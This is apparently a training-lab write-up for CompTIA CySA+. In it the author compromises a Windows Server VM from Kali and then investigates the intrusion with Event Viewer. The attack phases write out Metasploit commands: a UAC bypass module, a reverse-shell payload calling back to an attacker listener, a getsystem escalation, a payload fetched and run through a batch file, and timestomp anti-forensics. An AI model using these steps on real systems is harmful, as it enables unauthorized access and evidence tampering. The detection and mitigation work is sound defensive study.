# 🛡️ Assisted Lab: Performing and Detecting Privilege Escalation

## 📌 Overview
In this lab, I simulated a full intrusion lifecycle against a Windows Server 2016 host (**MS10**) from a Kali attacker system (**KALI**). The intrusion included:
- Establishing an initial **reverse shell** (Meterpreter)
- Executing a **UAC bypass** to obtain a higher-integrity session
- Performing **privilege escalation to NT AUTHORITY\SYSTEM**
- Conducting **post-exploitation actions** (timestamp tampering + file creation)
- Switching to a defender role to **investigate evidence and IoCs** on MS10 using **Windows Event Viewer** and file-system artifacts

This lab reinforces how privilege escalation often leaves minimal “direct” logs for the exploit itself, but creates strong detection opportunities through **process creation, network connections, token privilege changes, and file/object access events**.

---

## 🎯 Objectives (CompTIA CySA+ Alignment)
- **1.1** Explain the importance of system and network architecture concepts in security operations  
- **1.2** Analyze indicators of potentially malicious activity  
- **1.3** Use appropriate tools/techniques to determine malicious activity  
- **1.4** Compare and contrast threat-intelligence and threat-hunting concepts  
- **2.4** Recommend controls to mitigate attacks and software vulnerabilities  
- **3.2** Perform incident response activities  
- **3.5** Explain concepts related to attack methodology frameworks  

---

## 🖥️ Lab Environment

| Component | Details |
|---|---|
| Attacker VM | **KALI** (Kali Linux) |
| Victim VM | **MS10** (Windows Server 2016) |
| Access Method | Reverse shell (Meterpreter) |
| Attacker IP / Listener | **10.1.16.66** |
| Initial C2 Port | **4444** |
| Elevated C2 Port | **4445** |

> Note: Kali VM does not support TypeText in this environment, so commands were typed manually.

---

## 🔹 Phase 1 — Initial Compromise (Reverse Shell)

### Attacker Actions (KALI)
Reviewed and executed the provided automation script:
```bash
cat exploit-reverse_tcp.sh
./exploit-reverse_tcp.sh
✅ Validation: Handler started successfully on 10.1.16.66:4444

Victim Actions (MS10 as user “Jaime”)
Executed the staged payload via batch script:

Run dialog:

C:\Users\jaime\Downloads\runme.bat

This downloaded safetool.exe (via HTTP) and executed it to establish the reverse shell.

Meterpreter Verification
text
Copy code
sysinfo
getuid
✅ User context of initial session: structureality\jaime

🔹 Phase 2 — Privilege Escalation via UAC Bypass → SYSTEM
Attempted Escalation
text
Copy code
getsystem
Initial attempts failed (expected in the lab).

Marking Intrusion Stage (Pre-Escalation)
text
Copy code
mkdir C:\\HR\\marked1
✅ Validation: Folder created.

UAC Bypass (MSF Local Exploit)
Moved the initial session to background and configured the UAC bypass module:

text
Copy code
background
sessions
search uac
use exploit/windows/local/bypassuac_comhijack
show options
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.1.16.66
set LPORT 4445
set session 1
exploit
After a new session opened:

text
Copy code
getuid
getsystem
getuid
✅ Confirmed escalation to: NT AUTHORITY\SYSTEM

Marking Intrusion Stage (Post-Escalation)
text
Copy code
mkdir C:\\HR\\marked2
✅ Validation: Folder created.

🔹 Phase 3 — Post-Exploitation Activities (Actions on Objectives)
Navigate to HR Directory + Verify Artifacts
text
Copy code
pwd
cd ..
cd ..
dir
cd HR
pwd
ls
Timestamp Manipulation (Timestomp)
Modified MACE timestamps on EMPLOYEES.csv:

text
Copy code
timestomp EMPLOYEES.csv -z "04/01/1992 12:34:56"
timestomp EMPLOYEES.csv -v
✅ Validation: File timestamp set to April 1, 1992.

Create Malicious “Note” File
Created important.txt and inserted a message:

text
Copy code
edit important.txt
# (vim) -> i -> type: Hacked! -> ESC -> :wq
cat important.txt
Cleanup (Terminate Sessions)
text
Copy code
exit
sessions -K
🔹 Phase 4 — Incident Investigation & IoC Discovery (Defender View on MS10)
File-System Evidence (C:\HR)
Observed suspicious folders and file anomalies:

C:\HR\marked1 (created outside normal business hours)

C:\HR\marked2

C:\HR\important.txt containing: “Hacked!”

C:\HR\EMPLOYEES.csv timestamps set far in the past (anti-forensics)

Recorded Times (From File Explorer)
Creation time of marked1: 5:41

Creation time of marked2: 5:47

Timestamp Question (EMPLOYEES.csv)
MAC date/time shown for EMPLOYEES.csv (due to 1-hour offset):
✅ April 1, 1992 1:34:56

🧾 Event Viewer Investigation (Windows Logs → Security)
Key IoCs and Evidence Found
1) Folder Creation Evidence (marked1)
Event ID: 4656

Account Name: ✅ jaime

Process Name: C:\Users\jaime\Downloads\safetool.exe
This ties file system object creation directly to the suspicious binary.

2) Reverse Shell Network Evidence (safetool.exe → Kali)
Searched for safetool.exe and located a Windows Filtering Platform event indicating:

Outbound connection from: 10.1.16.2 (MS10)

Destination: 10.1.16.66:4444 (KALI)

This supports initial C2 establishment.

3) Folder Creation Evidence (marked2)
Event ID: 4656

Security ID: ✅ SYSTEM

Process Name: C:\Windows\System32\rundll32.exe
This strongly indicates post-escalation activity performed by a privileged process context.

rundll32.exe Process ID: ✅ 0x860

4) Elevated Session Network Evidence (rundll32.exe → Kali)
Windows Filtering Platform event showed:

Outbound connection to: 10.1.16.66:4445
This aligns with the second Meterpreter session used for UAC bypass / privilege escalation.

5) Token Privilege Adjustments (Privilege Escalation Confirmation)
Located Event ID 4703 (“Token Right Adjusted Events”) entries:

Process: rundll32.exe

Process ID matches: ✅ 0x860
This is strong evidence of SYSTEM-level privilege adjustments following the escalation sequence.

6) Timestamp Manipulation Evidence (EMPLOYEES.csv)
Search for EMPLOYEES and locate the record showing:

ReadAttributes + WriteAttributes
This indicates a time attribute modification event, even if the log doesn’t store the exact old/new values.

7) File Creation Evidence (important.txt)
Search for important and locate:

WriteData events consistent with file creation and content write.

🔍 Indicators of Compromise Summary
Host-Based IoCs
Unknown executable: safetool.exe in user Downloads

Unexpected process behavior: rundll32.exe used in suspicious context

Folder markers: C:\HR\marked1, C:\HR\marked2

Anti-forensics: timestamp tampering on EMPLOYEES.csv

Defacement/attacker note: important.txt containing “Hacked!”

Network IoCs
Outbound reverse shell connections:

MS10 → 10.1.16.66:4444 (initial session)

MS10 → 10.1.16.66:4445 (elevated session)

🧠 Attack Methodology Framework Mapping (3.5)
Cyber Kill Chain (as used in this lab):

Weaponization/Delivery: payload staged via runme.bat + HTTP download of safetool.exe

Exploitation: reverse shell established to attacker listener

Installation/C2: Meterpreter session maintained

Privilege Escalation: UAC bypass → SYSTEM via bypassuac_comhijack + getsystem

Actions on Objectives: timestomp + file creation + directory marking

🛡️ Recommendations & Mitigations (2.4)
Prevent Initial Access
Block untrusted binaries from user directories (AppLocker / WDAC)

Disable/limit bitsadmin usage and monitor for LOLBins abuse

Web filtering + attachment controls to reduce phishing execution success

Reduce Privilege Escalation Risk
Enforce least privilege (remove users from local admins if possible)

Tighten UAC settings and harden UAC bypass vectors

Patch management and exploit mitigation policies (ASR rules, Defender Exploit Guard)

Improve Detection & Response
Alert on:

rundll32.exe unusual network connections

outbound connections to uncommon ports (4444/4445)

suspicious file attribute edits (WriteAttributes) in sensitive directories

creation of unknown folders/files in protected business paths (like C:\HR)

Centralize Security logs into SIEM (Microsoft Sentinel/Splunk/etc.)

Enable Sysmon for richer process/network telemetry (Event IDs 1, 3, 11, etc.)

📸 Screenshot Proof of Work
https://imgur.com/a/jWJ1Is5 
